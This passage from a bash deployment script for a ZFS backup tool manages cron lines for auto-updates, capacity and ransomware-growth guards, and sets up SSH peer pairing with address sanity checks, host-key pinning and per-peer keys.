   | sed -n "/^# BEGIN $CRON_HOST_BLOCK/,/^# END $CRON_HOST_BLOCK/p" \
   | grep_q -xF "$PULL_LINE"; then
    _in_block=1
fi

if [ "$_match_count" -eq 1 ] && [ "$_exact_count" -eq 1 ] && [ "$_in_block" -eq 1 ]; then
    log "auto-update cron line already current, in the '$CRON_HOST_BLOCK' block, leaving it alone"
elif [ "$CHECK_ONLY" -eq 1 ]; then
    if [ "$_match_count" -eq 0 ]; then
        warn_fix "auto-update cron line MISSING -- this host would never pick up updates"
    elif [ "$_match_count" -eq 1 ] && [ "$_exact_count" -eq 1 ]; then
        warn_fix "auto-update cron line is present and current but LOOSE, outside the '$CRON_HOST_BLOCK' block -- a plain run adopts it into the block"
    else
        warn_fix "auto-update cron line needs normalization ($_match_count matching line(s) found, $_exact_count already exact) -- re-run $NOCHECK_HINT. Its rollback point is overwritten hourly if it is still the old bare-pull form, see REV-20260729-003."
    fi
else
    # Every matching line (old shapes, duplicates of the current shape, or a
    # mix) is dropped and exactly one current line is installed -- normalizing
    # to one, not leaving whichever shape happened to be checked first (F4:
    # the previous version left an old duplicate in place forever whenever a
    # current-shaped line already existed alongside it).
    #
    # ensure, not adopt: unlike the capacity line, the point here IS to rewrite.
    # The three historical spellings are listed so they are dropped wherever
    # they sit -- loose or already inside the block.
    _updater_shapes="$REPO_DIR/deploy.sh --self-update
cd $REPO_DIR && git pull --ff-only origin main"
    if cron_block_ensure_line root "$CRON_HOST_BLOCK" \
           "$UPDATE_STATE_DIR/update-control.sh --self-update" \
           "$PULL_LINE" "$CRON_HOST_TAIL" "$_updater_shapes"; then
        log "normalized auto-update cron line(s) ($_match_count found) to one current line in the '$CRON_HOST_BLOCK' block"
    else
        warn "could not install the auto-update cron line: $CRON_ERR -- this host would stop picking up updates"
    fi
fi
# The replacement lands at the END of the crontab, always AFTER gen-cron.sh's
# "# END zfs-backup-managed" marker, so the next `gen-cron.sh --install` -- which
# rewrites everything between the markers -- cannot wipe it. Verified on all
# four hosts.

# ---- which revision is actually live here ----
# F4's visibility half. Cheap, and it answers the question an operator actually
# has in front of a host: is this the code I think it is?
if [ -d "$REPO_DIR/.git" ]; then
    _rev=$(git -C "$REPO_DIR" rev-parse --short HEAD 2>/dev/null || echo '?')
    _subj=$(git -C "$REPO_DIR" log -1 --format=%s 2>/dev/null | cut -c1-60)
    log "active revision: $_rev  $_subj"
    if [ -n "$(git -C "$REPO_DIR" status --porcelain 2>/dev/null)" ]; then
        warn "the checkout at $REPO_DIR has LOCAL MODIFICATIONS -- the next fast-forward will fail and this host will silently stop updating"
    fi
    _behind=$(git -C "$REPO_DIR" rev-list --count HEAD..origin/main 2>/dev/null || echo 0)
    case "$_behind" in
        0) ;;
        *) log "$_behind commit(s) behind the last fetched origin/main -- the hourly update will catch up" ;;
    esac
    if [ -L "$UPDATE_HOLD_FILE" ] || [ -L "$PREV_REV_FILE" ]; then
        warn "update-control state at $UPDATE_STATE_DIR contains a symlink where a plain file is expected -- --self-update/--rollback/--resume-updates will all refuse to run until this is resolved manually: ls -la $UPDATE_STATE_DIR"
    else
        if [ -e "$UPDATE_HOLD_FILE" ]; then
            warn "AUTOMATIC UPDATES ARE HELD: $(read_state_file "$UPDATE_HOLD_FILE")"
            # #259: the second line continues the first (four spaces): one hold is one problem
            warn "    this host will not move until: bash $REPO_DIR/deploy.sh --resume-updates"
        fi
        if [ -f "$PREV_REV_FILE" ]; then
            log "rollback available to $(read_state_file "$PREV_REV_FILE" | cut -c1-8)  (bash $REPO_DIR/deploy.sh --rollback)"
        else
            log "no rollback point recorded yet -- the next real update records one"
        fi
    fi
    # Left over from 75bf956, which wrote this every hour whether anything
    # changed or not. Superseded by previous-revision; removed so nobody trusts
    # a name that never meant what it said.
    if [ -e "$ALERT_SHARED_DIR/last-known-good" ] && [ "$CHECK_ONLY" -eq 0 ]; then
        rm -f "$ALERT_SHARED_DIR/last-known-good"
        log "removed the stale last-known-good file (its value was overwritten hourly, see REV-20260729-003)"
    fi
fi

# ------------------------------------------------------------------------------
log "Phase 6: single-instance lock sanity check (flock)"
# ------------------------------------------------------------------------------
TESTLOCK="/tmp/deploy_flock_test.$$"
( exec 200>"$TESTLOCK"; flock 200; sleep 3 ) &
HOLDER=$!
sleep 1
if ( exec 201>"$TESTLOCK"; flock -n 201 ); then
    warn "flock did NOT block a concurrent holder -- locking will not work as expected on this host/filesystem"
else
    log "flock correctly blocked a concurrent holder -- locking works"
fi
wait "$HOLDER" 2>/dev/null
rm -f "$TESTLOCK"

# ------------------------------------------------------------------------------
log "Phase 7: check-pool-capacity.sh (pool/quota capacity alerting)"
# ------------------------------------------------------------------------------
# Catches slow-fill pool/quota exhaustion BEFORE it turns into a job failure --
# notify-fail.sh only fires after a snapsend/delsnaps job has already broken.
# Added 2026-07-10 after a real incident: pve2's hdd pool hit 96% full and a
# fileserver LXC (subvol-101-disk-1) was independently at 91% of its own
# refquota, neither of which any existing alert would have caught in advance.
CAPACITY_SCRIPT="/root/scripts/check-pool-capacity.sh"
host_script_ensure check-pool-capacity.sh "$CAPACITY_SCRIPT" 0755 \
    "no early warning before a pool fills up" \
    "mails on its own instead of joining the daily digest"

# 06:30, before the 07:00 digest: at 08:00 (the default until 1.0.87) a warning waited 23 hours for its mail.
_sched_cap="$(settings_time_to_cron "$(settings_get capacity.check_time 06:30)" 2>/dev/null)" || _sched_cap="30 6 * * *"
CAPACITY_LINE="${_sched_cap:-30 6 * * *} $CAPACITY_SCRIPT 2>>/root/scripts/cron.log"
# The old default's exact line, on a host whose settings name no time, follows the default.
# Any other time, spelling or a check_time in the settings file: only its place is ours. The first
# line naming the script decides, as in cron_block_adopt_line: that is the one that stays.
capacity_line_install() {   # rc and CRON_* as the two helpers leave them; CAPACITY_MOVED=1 = rescheduled
    local old="0 8 * * * $CAPACITY_SCRIPT 2>>/root/scripts/cron.log"
    CAPACITY_MOVED=0
    if [ -z "$(settings_get capacity.check_time '')" ] && [ "$(crontab -l 2>/dev/null | grep -F -- "$CAPACITY_SCRIPT" | sed -n 1p)" = "$old" ]; then
        cron_block_ensure_line root "$CRON_HOST_BLOCK" "$CAPACITY_SCRIPT" "$CAPACITY_LINE" "$CRON_HOST_TAIL" || return
        CAPACITY_MOVED=1; return 0
    fi
    cron_block_adopt_line root "$CRON_HOST_BLOCK" "$CAPACITY_SCRIPT" "$CAPACITY_LINE" "$CRON_HOST_TAIL"
}
if [ "$CHECK_ONLY" -eq 1 ]; then
    if ! crontab -l 2>/dev/null | grep_q -F "$CAPACITY_SCRIPT"; then
        warn_fix "capacity-check cron line MISSING -- no early warning before a pool fills up"
    elif ! crontab -l 2>/dev/null | sed -n "/^# BEGIN $CRON_HOST_BLOCK/,/^# END $CRON_HOST_BLOCK/p" | grep_q -F "$CAPACITY_SCRIPT"; then
        warn_fix "capacity-check cron line is present but LOOSE, outside the '$CRON_HOST_BLOCK' block -- a plain run adopts it into the block, keeping its current schedule"
    else
        log "capacity-check cron line already in the '$CRON_HOST_BLOCK' block"
    fi
else
    # adopt, not ensure: an operator who moved this to 06:00 keeps 06:00. Only
    # the line's LOCATION is this run's business.
    if capacity_line_install; then
        if [ "$CAPACITY_MOVED" -eq 1 ]; then
            log "capacity-check cron line moved from the old default 08:00 to: $CAPACITY_LINE (another time: zfs-backup.sh settings set capacity.check_time=HH:MM --yes)"
        elif [ "${CRON_CHANGED:-0}" -eq 0 ]; then
            log "capacity-check cron line already in the '$CRON_HOST_BLOCK' block, leaving it alone"
        elif [ "${CRON_ADOPTED:-0}" -gt 0 ]; then
            log "moved the capacity-check cron line into the '$CRON_HOST_BLOCK' block (schedule unchanged)"
        else
            log "added capacity-check cron line: $CAPACITY_LINE"
        fi
    else
        warn "could not install the capacity-check cron line: $CRON_ERR"
    fi
fi

# U35 (owner 2026-10-20): the CAPACITY GUARD -- above [capacity] guard_at it deletes our
# oldest snapshots, finest tier first, keeping the newest guard_min_keep of each tier.
# The line is always installed; the script itself does nothing while [capacity] guard =
# off (the default -- the admin turns it on in F10), so switching it needs no cron edit.
GUARD_SCRIPT="/root/scripts/capacity-guard.sh"
host_script_ensure capacity-guard.sh "$GUARD_SCRIPT" 0755 \
    "no capacity guard (off by default anyway)" \
    "cannot prune when a pool fills up, even if turned on in F10"
GUARD_LINE="*/15 * * * * $GUARD_SCRIPT 2>>/root/scripts/cron.log"
if [ "$CHECK_ONLY" -eq 1 ]; then
    crontab -l 2>/dev/null | grep_q -F "$GUARD_SCRIPT" \
        && log "capacity-guard cron line present" \
        || warn_fix "capacity-guard cron line MISSING -- the guard cannot run even when turned on"
elif cron_block_adopt_line root "$CRON_HOST_BLOCK" "$GUARD_SCRIPT" "$GUARD_LINE" "$CRON_HOST_TAIL"; then
    if [ "${CRON_CHANGED:-0}" -eq 0 ]; then log "capacity-guard cron line already in the '$CRON_HOST_BLOCK' block"
    elif [ "${CRON_ADOPTED:-0}" -gt 0 ]; then log "moved capacity-guard cron line into the '$CRON_HOST_BLOCK' block (schedule unchanged)"
    else log "added capacity-guard cron line: $GUARD_LINE"; fi
else
    warn "could not install the capacity-guard cron line: $CRON_ERR"
fi

# U50 (owner 2026-10-21): the GROWTH GUARD -- alarm only, when the newest increment of one
# of our datasets is many times its norm AND hardly compresses (what encryption by
# ransomware looks like). Same shape as the capacity guard: the line is always installed,
# the script does nothing while [growth] alert = off (the default; F10 turns it on).
GROWTH_SCRIPT="/root/scripts/growth-guard.sh"
host_script_ensure growth-guard.sh "$GROWTH_SCRIPT" 0755 \
    "no growth guard (off by default anyway)" \
    "no alarm on a suspicious incompressible increment, even if turned on in F10"
GROWTH_LINE="23 * * * * $GROWTH_SCRIPT 2>>/root/scripts/cron.log"
if [ "$CHECK_ONLY" -eq 1 ]; then
    crontab -l 2>/dev/null | grep_q -F "$GROWTH_SCRIPT" \
        && log "growth-guard cron line present" \
        || warn_fix "growth-guard cron line MISSING -- the growth alarm cannot run even when turned on"
elif cron_block_adopt_line root "$CRON_HOST_BLOCK" "$GROWTH_SCRIPT" "$GROWTH_LINE" "$CRON_HOST_TAIL"; then
    if [ "${CRON_CHANGED:-0}" -eq 0 ]; then log "growth-guard cron line already in the '$CRON_HOST_BLOCK' block"
    elif [ "${CRON_ADOPTED:-0}" -gt 0 ]; then log "moved growth-guard cron line into the '$CRON_HOST_BLOCK' block (schedule unchanged)"
    else log "added growth-guard cron line: $GROWTH_LINE"; fi
else
    warn "could not install the growth-guard cron line: $CRON_ERR"
fi

echo
log "===================================================================="
log "Dependency summary"
log "===================================================================="
if [ -n "$MISSING_OPTIONAL" ]; then
    warn_fix "still missing:$MISSING_OPTIONAL"
    case "$MISSING_OPTIONAL" in
        *zstd*) warn_fix "  zstd is the DEFAULT compressor -- every cron line using -z will FAIL on this host until it is installed, or you must pass -g to force pigz instead" ;;
    esac
    case "$MISSING_OPTIONAL" in
        *mail*) warn_fix "  without 'mail' this host can run backups but cannot TELL YOU when one breaks -- fix before relying on it unattended" ;;
    esac
    case "$MISSING_OPTIONAL" in
        *ssh*)  warn_fix "  without ssh only local (same-host) jobs will work" ;;
    esac
else
    log "all dependencies present"
fi
# B35 (#232, #234, #235): can apt fetch what is missing; old v1.x scripts in cron; Proxmox
# leftovers. The old-set check runs on an install too -- it is about to start the second set.
[ "$CHECK_ONLY" -eq 1 ] && audit_apt_reach
audit_old_set
[ "$CHECK_ONLY" -eq 1 ] && audit_pve_leftovers
if [ "$PHASES_QUIET_ON" = 1 ]; then
    trap - EXIT
    phases_unquiet
    grep -E '^!!!|still missing' "$PHASES_LOG" | head -8 >&2
    log "host deployment phases: done on $(hostname -s 2>/dev/null || hostname) (details: $PHASES_LOG)"
fi

# ------------------------------------------------------------------------------
# Peer pairing (--pair / --join) -- see PAIRING-DESIGN.md for the full design.
# Two hosts with NO prior trust (not necessarily a Proxmox cluster). Runs after
# the dependency/repo/alerting/capacity phases above, but is otherwise a
# separate one-shot operation: it deliberately does NOT touch Phase 8's
# BACKUP_USER account below (a different, unrelated delegation) and never
# adds cron lines -- those are gen-cron.sh's, through the GUI or zfs-backup.sh.
# ------------------------------------------------------------------------------
# PEER_STATE_DIR/PEER_KEY_DIR and the path helpers built from them moved to
# just above do_join_check -- do_commit_scope_check needs peer_manifest_path
# and peer_scope_path, and its dispatch runs before the root check, which is
# well before this section is reached in a normal top-to-bottom read of the
# script's own execution order.

# True for addresses that can only be on a private network: RFC1918, loopback,
# link-local, CGNAT, and their IPv6 equivalents (ULA fc00::/7, fe80::/10, ::1).
is_private_addr() {
    case "$1" in
        10.*|127.*|192.168.*|169.254.*) return 0 ;;
        172.1[6-9].*|172.2[0-9].*|172.3[01].*) return 0 ;;
        100.6[4-9].*|100.[7-9][0-9].*|100.1[01][0-9].*|100.12[0-7].*) return 0 ;;
        ::1|fc*:*|fd*:*|fe8*:*|fe9*:*|fea*:*|feb*:*) return 0 ;;
    esac
    return 1
}

# --peer is fed straight to ssh-keyscan, whose whole job is to trust whatever
# answers. If the name is wrong the pairing does not fail -- it succeeds against
# somebody else, pinning a stranger's host key and then sending the pairing key
# out to them on the next --draft-config.
#
# This is not hypothetical. On site-a, `pve2` from pve1 has no /etc/hosts
# entry, so the resolver appends the search domain and `getent hosts pve2`
# answers with FOUR public addresses belonging to the real, unrelated
# example.org. Nothing in the flow noticed: the fingerprint was printed with
# a "CONFIRM this" line and the script carried on.
#
# Two fingerprints of that failure, both refused:
#   - more than one distinct address for one peer -- a real peer has one, a
#     search-domain accident routinely has several
#   - a public address, which no LAN pairing should ever produce
# A literal IP is exempt: no resolution happened, so there is nothing to have
# gone wrong, and a WAN pairing (which PAIRING-DESIGN.md allows) can always be
# addressed that way -- or with --allow-public-peer, deliberately.
assert_peer_address_sane() {
    case "$PEER_HOST" in
        *[!0-9.]*) ;;                     # not a bare IPv4 literal, keep checking
        *) log "peer address $PEER_HOST is a literal IP -- no name resolution involved"; return 0 ;;
    esac
    case "$PEER_HOST" in
        *:*) log "peer address $PEER_HOST is a literal IPv6 -- no name resolution involved"; return 0 ;;
    esac

    local addrs
    addrs=$(getent ahosts "$PEER_HOST" 2>/dev/null | awk '{print $1}' | sort -u)
    [ -n "$addrs" ] || die "--peer='$PEER_HOST' does not resolve on this host -- add it to /etc/hosts or pass the IP address directly"

    local count; count=$(printf '%s\n' "$addrs" | wc -l)
    if [ "$count" -gt 1 ]; then
        die "--peer='$PEER_HOST' resolves to $count different addresses ($(printf '%s' "$addrs" | tr '\n' ' ')) -- a peer has one. This is the signature of a search domain answering for a name that has no local entry, and ssh-keyscan would happily pin whichever of them replies first. Add '$PEER_HOST' to /etc/hosts, or pass the IP address to --peer."
    fi

    log "peer $PEER_HOST resolves to $addrs"
    if ! is_private_addr "$addrs"; then
        [ "$PEER_ALLOW_PUBLIC" -eq 1 ] || die "--peer='$PEER_HOST' resolves to $addrs, which is a PUBLIC address. If that is genuinely your peer over a WAN, re-run with --allow-public-peer (or pass the IP directly); if it is not, you were one command away from pinning a stranger's host key."
        warn "pairing with a PUBLIC address $addrs because --allow-public-peer was given -- verify the fingerprint below with extra care"
    fi
}

# The scanned host key belongs to the RELATIONSHIP, not to whichever account
# happened to run --pair. It is therefore written to a per-peer file holding
# exactly one key -- what the generated job points -k at -- as well as to
# /root/.ssh/known_hosts, which deploy.sh's own ssh calls read (--revoke-old
# connects with StrictHostKeyChecking=yes).
pin_host_key() {
    local scan="$1" file="$2"
    if grep -qF "$scan" "$file" 2>/dev/null; then
        log "host key for $PEER_HOST already pinned in $file"
        return 0
    fi
    printf '%s\n' "$scan" >> "$file" || die "could not write $file"
    log "pinned $PEER_HOST's host key to $file"
}

# Hole the pairing feature had until 2026-07-29: the key lives in
# /root/.ssh/pairing (0700, root), but for --role=pull the job that uses it is a
# snapget.sh cron line, and the whole point of a delegated account is that this
# line does NOT run as root. -K pointed at a file the running account could not
# read, and nothing said so until the job failed.
#
# The pinned host key had the identical hole one layer down, and both are
# installed HERE, by one function, on purpose: they are the two halves of "this
# job authenticates the peer and the peer authenticates this job", they are
# wanted at exactly the same moments, and keeping them in separate functions is
# how one of them silently stops being refreshed on rotation.
#
# The copy is deliberate rather than a chmod: /root/.ssh/pairing stays 0700 and
# root-owned, and only the ONE key for this relationship crosses over.
install_local_pairing_files() {
    local src_key="$1" src_kh="$2" label="$3" user="$4"
    local home_dir; home_dir=$(getent passwd "$user" | cut -d: -f6)
    [ -n "$home_dir" ] || die "cannot determine home directory for --local-user='$user'"
    local group; group=$(id -gn "$user")
    mkdir -p "$home_dir/.ssh"
    chown "$user:$group" "$home_dir/.ssh"
    chmod 700 "$home_dir/.ssh"

    local dest="$home_dir/.ssh/pairing-${label}_ed25519"
    install -o "$user" -g "$group" -m 600 "$src_key" "$dest" \
        || die "could not install a readable copy of the pairing key at $dest"
    log "installed a copy of the pairing key for $user: $dest"

    # Missing only for a pairing made before host-key pinning existed. Not
    # fatal: the key half is what makes the job work at all, and --draft-config
    # notices the absent file and declines to emit a -k pointing at nothing.
    if [ -f "$src_kh" ]; then
        local dest_kh="$home_dir/.ssh/pairing-${label}_known_hosts"
        install -o "$user" -g "$group" -m 600 "$src_kh" "$dest_kh" \
            || die "could not install a readable copy of the pinned host key at $dest_kh"
        log "installed the pinned host key for $user: $dest_kh"
    else
        warn "no pinned host-key file at $src_kh -- $user gets no -k, jobs will fall back to accept-new. Re-run --pair to create it."
    fi
    # Deliberately prints nothing but the log lines: an earlier version also
    # echoed $dest as a return value, which forced callers to redirect stdout
    # and silently swallowed the log with it. Callers that need a path ask
    # local_keyfile_path / local_knownhosts_path instead.
}

# local_keyfile_path / local_knownhosts_path -- where the GENERATED job should
# look for the key and the pinned host key (the local-user copy when there is
# one, otherwise root's original) -- live in lib-pairing.sh.

# do_pair -- runs on the host that will connect (collector for pull, source
# for push). Generates/reuses a key dedicated to THIS relationship, pins the
# peer's host key, and produces the wsad for manual transfer.
# Which peer-mode a RE-PAIR should carry, given what this invocation named and
# what the manifest saved. Its own function so the rule can be exercised: the
# call site lives deep inside do_pair, whose scp/ssh orchestration needs a real
# second host and root, so nothing there is testable without one.
#
# THE RULE: mode and an explicit dataset list are ALTERNATIVES -- peer.conf may
# carry one, never both, and do_join refuses a package that carries both by
# name. Naming datasets on THIS command line is therefore choosing the
# dataset-driven form, and a mode inherited from an earlier pairing must give
# way to it. With neither named, inheritance stands: that is the case the
# inheritance was written for, where "didn't type it" must not drift back to a
# CLI default.
pair_mode_after_inheritance() {   # <requested mode> <requested datasets> <saved mode>
    local requested_mode="$1" requested_datasets="$2" saved_mode="$3"
    [ -n "$requested_mode" ] && { printf '%s' "$requested_mode"; return 0; }
    [ -n "$requested_datasets" ] && return 0
    printf '%s' "$saved_mode"
}

# peer_manifest_is_join <path> -> 0 when <path> is a JOIN-side manifest
#
# Pairing manifests are keyed by the peer's label (its address or name), join
# manifests by the collector's label -- one directory. A peer NAMED like a
# collector this host joined ("pve10") gives --pair/--unpair the join manifest's
# path: --unpair deleted it and --leave then had nothing to read, while
# --uninstall pointed at --leave (install test, 2026-11-05).
peer_manifest_is_join() {
    [ -r "$1" ] && grep -q '^PEER_JOIN_ROLE=' "$1" && ! grep -q '^PEER_SAVED_ROLE=' "$1"
}

do_pair() {
    local label; label=$(peer_label "$PEER_HOST")
    local mpath; mpath=$(peer_manifest_path "$label")
    if peer_manifest_is_join "$mpath"; then
        die "$mpath is the JOIN manifest of collector '$label' (this host joined it), not a pairing with '$PEER_HOST' -- that one is ended by deploy.sh --leave=$label. Name the peer by its address instead (--pair=<IP>). Nothing was changed."
    fi
    mkdir -p "$PEER_STATE_DIR" "$PEER_KEY_DIR"
    chmod 700 "$PEER_KEY_DIR"

    if [ "$PEER_UNPAIR" -eq 1 ]; then
        do_unpair "$label" "$mpath"
        return
    fi
    if [ "$PEER_REVOKE_OLD" -eq 1 ]; then
        do_revoke_old "$label" "$mpath"
        return
    fi
    if [ "$PEER_DRAFT_CONFIG" -eq 1 ]; then
        do_draft_config "$label" "$mpath"
        return
    fi

    if [ "$PEER_ROTATE" -eq 1 ]; then
        [ -r "$mpath" ] || die "--rotate needs an existing pairing for '$PEER_HOST' -- run --pair once first (without --rotate)"
        record_load manifest "$mpath"
        [ "${PEER_ROTATING:-no}" = "yes" ] && die "peer '$PEER_HOST' already has a rotation in progress -- finish it with --revoke-old first, or remove ${PEER_KEY_DIR}/${label}_ed25519.new manually to restart"
        PEER_ROLE="${PEER_SAVED_ROLE:-$PEER_ROLE}"
        PEER_TARGET="${PEER_SAVED_TARGET:-$PEER_TARGET}"
        PEER_AS="${PEER_SAVED_AS:-$PEER_AS}"
        PEER_MODE="${PEER_SAVED_MODE:-$PEER_MODE}"
        [ -n "$PEER_DATASETS" ] || PEER_DATASETS="${PEER_SAVED_DATASETS:-}"
        [ -n "$PEER_REQUESTED" ] || PEER_REQUESTED="${PEER_SAVED_REQUESTED:-}"
        [ -n "$PEER_LOCAL_USER" ] || PEER_LOCAL_USER="${PEER_SAVED_LOCAL_USER:-}"
        [ "$PEER_PORT_GIVEN" -eq 1 ] || PEER_PORT="${PEER_SAVED_PORT:-$PEER_PORT}"
        # REV F4. The manifest is written unconditionally at the bottom of this
        # function, so a field that is not inherited here is not "left alone" --
        # it is ERASED. Every other operational field is inherited; bandwidth was
        # not, which made a key rotation silently uncap the link.
        [ "$PEER_BANDWIDTH_GIVEN" -eq 1 ] || PEER_BANDWIDTH="${PEER_SAVED_BANDWIDTH:-}"
    else
        if [ -r "$mpath" ]; then
            # Re-pairing an existing relationship. Role/target/account-mode/
            # peer-mode are identity-defining for this relationship and must
            # NOT silently drift back to CLI defaults just because this
            # invocation didn't repeat them -- --role/--as default to
            # "pull"/"delegated" whether or not the admin typed them, so
            # there is no way to tell "typed the default" from "didn't type
            # it at all". The saved manifest always wins for these four; only
            # the dataset list is allowed to change here (additively, below).
            local requested_datasets="$PEER_DATASETS" requested_named="$PEER_REQUESTED"
            local requested_mode="$PEER_MODE"
            record_load manifest "$mpath"
            PEER_ROLE="${PEER_SAVED_ROLE:-$PEER_ROLE}"
            PEER_TARGET="${PEER_SAVED_TARGET:-$PEER_TARGET}"
            PEER_AS="${PEER_SAVED_AS:-$PEER_AS}"
            PEER_MODE="${PEER_SAVED_MODE:-$PEER_MODE}"
            [ -n "$requested_datasets" ] && PEER_DATASETS="$requested_datasets" || PEER_DATASETS="${PEER_SAVED_DATASETS:-}"
            # MODE AND DATASETS ARE ALTERNATIVES, and this branch is the only
            # place that forgot it. The fresh-pairing branch below enforces
            # "one or the other"; here the mode was inherited unconditionally,
            # so re-pairing a peer that ONCE had a mode while naming an
            # explicit dataset list produced a package carrying both -- which
            # this file's own --join then refuses, by name:
            #
            #   peer.conf carries both PEER_CONF_MODE and PEER_CONF_DATASETS
            #
            # Measured on pve9 2026-09-01: the collector could not enrol a
            # second dataset from a peer it had already paired with, and the
            # refusal came from the joining side, about a package this side
            # had just written. The caller is not at fault -- zfs-backup.sh
            # passes --mode OR --peer-datasets, never both.
            #
            # So the invocation decides, exactly as it does for the list one
            # line up: naming datasets IS choosing the dataset-driven form.
            # Inheritance survives for the case it was written for, a re-pair
            # that names neither.
            local _newmode
            _newmode="$(pair_mode_after_inheritance "$requested_mode" "$requested_datasets" "${PEER_SAVED_MODE:-}")"
            if [ -n "$PEER_MODE" ] && [ -z "$_newmode" ]; then
                log "peer '$PEER_HOST' was paired with mode '$PEER_MODE'; this run names datasets explicitly, so the relationship is dataset-driven and the mode is dropped"
            fi
            PEER_MODE="$_newmode"
            # Same rule as the dataset list one line up: a value given on THIS
            # command line wins, otherwise the manifest's survives. A re-run of
            # the same one-command enrolment (the documented way to resume it)
            # therefore keeps naming what it named the first time.
            [ -n "$requested_named" ] && PEER_REQUESTED="$requested_named" || PEER_REQUESTED="${PEER_SAVED_REQUESTED:-}"
            # --local-user and --port are operational, not identity-defining
            # (which account runs cron here, and which port sshd listens on,
            # can legitimately change), so a given value wins.
            [ -n "$PEER_LOCAL_USER" ] || PEER_LOCAL_USER="${PEER_SAVED_LOCAL_USER:-}"
            [ "$PEER_PORT_GIVEN" -eq 1 ] || PEER_PORT="${PEER_SAVED_PORT:-$PEER_PORT}"
            # REV F4, and this is the path an operator actually walks: re-pairing
            # to add a dataset, to refresh the wsad, to resume an interrupted
            # enrolment. None of those mention bandwidth, and every one of them
            # used to write PEER_SAVED_BANDWIDTH= (empty) over the existing cap.
            # The loss is invisible in the direction nobody notices: a link that
            # is FASTER than it should be still succeeds.
            [ "$PEER_BANDWIDTH_GIVEN" -eq 1 ] || PEER_BANDWIDTH="${PEER_SAVED_BANDWIDTH:-}"
            if [ "$PEER_BANDWIDTH_GIVEN" -eq 1 ] && [ "${PEER_SAVED_BANDWIDTH:-}" != "$PEER_BANDWIDTH" ]; then
                # F4 second half, said out loud rather than fixed silently. The
                # manifest is the pair's record, but an ACTIVE relationship
                # carries the cap MATERIALISED in its [dataset:] section and in
                # the installed cron line. Re-pairing does not rewrite those.
                log "link cap for '$PEER_HOST': '${PEER_SAVED_BANDWIDTH:-<none>}' -> '${PEER_BANDWIDTH:-<none>}' in the manifest"
                log "NOTE: relationships already ACTIVE against this peer keep running with the OLD cap until each is re-activated -- the value is materialised in their config sections and cron lines, and --pair does not rewrite those. Re-activate them (zfs-backup.sh activate <name>) to make the new cap take effect, and diff the crontab as usual."
            fi
            log "peer '$PEER_HOST' already paired -- reusing the existing key/role/target/account-mode, refreshing the bundle"
            if [ -n "$requested_datasets" ] && [ "${PEER_SAVED_DATASETS:-}" != "$requested_datasets" ]; then
                log "dataset list changed: '${PEER_SAVED_DATASETS:-}' -> '$requested_datasets'"
                log "(additive only on the --join side -- nothing already granted is ever revoked automatically)"
            fi
        else
            if [ -n "$PEER_MODE" ]; then
                # F1: the whole point is that the collector operator does not
                # have to name the source's datasets. --target is likewise not
                # required here for mode=backup -- "inherits the server
                # default target" (F1) is the wrapper's job (zfs-backup.sh's
                # own DEFAULT_TARGET), resolved before it ever calls
                # deploy.sh; --mode=sync already refused a --target above.
                :
            else
                [ -n "$PEER_DATASETS" ] || die "--pair requires --peer-datasets=\"...\" (or --mode=backup|sync for a high-level relationship that defers dataset selection to the peer)"
                [ -n "$PEER_TARGET" ] || die "--pair requires --target=DATASET"
            fi
        fi
    fi

    local keyfile="$PEER_KEY_DIR/${label}_ed25519"
    local active_keyfile="$keyfile"

    # ---- host key pinning: ssh-keyscan needs no prior trust, so this adds
    # zero manual steps compared to today's accept-new (see PAIRING-DESIGN.md,
    # decision B). It trusts whatever answers, so WHO answers is settled first. --
    assert_peer_address_sane
    log "fetching host key for $PEER_HOST:$PEER_PORT via ssh-keyscan..."
    local scan; scan=$(ssh-keyscan -p "$PEER_PORT" -t ed25519 "$PEER_HOST" 2>/dev/null)
    [ -n "$scan" ] || die "ssh-keyscan got nothing back from $PEER_HOST:$PEER_PORT -- host unreachable, wrong port, or sshd not up yet"
    local fp; fp=$(printf '%s\n' "$scan" | ssh-keygen -lf - 2>/dev/null | head -1)
    log "host key fingerprint for $PEER_HOST: $fp"
    log "CONFIRM this matches what you see connecting to $PEER_HOST directly before relying on it."
    mkdir -p /root/.ssh; chmod 700 /root/.ssh
    pin_host_key "$scan" /root/.ssh/known_hosts
    local peer_kh="$PEER_KEY_DIR/${label}_known_hosts"
    pin_host_key "$scan" "$peer_kh"

    # ---- dedicated per-peer keypair ----
    if [ "$PEER_ROTATE" -eq 1 ]; then
        active_keyfile="${keyfile}.new"
        [ -f "$active_keyfile" ] && die "a rotation is already in progress ($active_keyfile exists)"
        ssh-keygen -t ed25519 -N '' -f "$active_keyfile" -C "pairing-${label}-rotated-$(date +%Y%m%d)" \
            || die "ssh-keygen failed"
        log "generated a NEW key for rotation: $active_keyfile (old key untouched, both work until --revoke-old)"
    elif [ -f "$keyfile" ]; then
        log "keypair for '$PEER_HOST' already exists ($keyfile), reusing it -- pass --rotate to replace it instead"
    else
        ssh-keygen -t ed25519 -N '' -f "$keyfile" -C "pairing-${label}-$(date +%Y%m%d)" \
            || die "ssh-keygen failed"
        log "generated keypair for '$PEER_HOST': $keyfile"
    fi

    # ---- make the key usable by the account that will actually run the jobs.
    # NOT during --rotate: mid-rotation the new key is unproven, and the running
    # cron must keep using the old one until --revoke-old promotes it (which
    # refreshes this copy). That is what makes rotation zero-downtime for a
    # delegated account too, not just for root. ----
    if [ -n "$PEER_LOCAL_USER" ] && [ "$PEER_ROTATE" -eq 0 ]; then
        install_local_pairing_files "$keyfile" "$peer_kh" "$label" "$PEER_LOCAL_USER"
    fi

    # ---- target dataset: created HERE only for pull (local to this host).
    # For push the target is remote -- there is no trust to the peer yet at
    # --pair time, so that creation happens during --join instead.
    # Per the naming convention (<target>/<host-zrodla>/<dataset>), the actual
    # per-relationship root is target/label, not the bare target -- otherwise
    # a second peer pairing to the same --target parent would land in the same
    # spot. ----
    # REV-20260804-042 Gate I, found live: --mode=sync deliberately refuses
    # --target (F3/U7 -- sync reproduces the source's own paths 1:1, there is
    # no separate target root to namespace under), so PEER_TARGET is empty
    # for a sync-mode pull relationship. The block below assumed a pull
    # relationship always has a non-empty target and built "$PEER_TARGET/$label"
    # unconditionally -- for sync that collapses to "/$label", a bare
    # leading-slash path `zfs create -p` correctly refuses. Sync mode has
    # never actually paired live before this gate ran. Whatever path a sync
    # relationship eventually receives into is created on demand at receive
    # time (snapget.sh/zfs receive -p), the same way a brand-new multi-level
    # backup-mode target already is -- there is nothing meaningful to
    # pre-create or delegate here for it.
    if [ "$PEER_ROLE" = "pull" ] && [ "$PEER_ROTATE" -eq 0 ] && [ -n "$PEER_TARGET" ]; then
        local dest_root="$PEER_TARGET/${PEER_LANDING:-$label}"
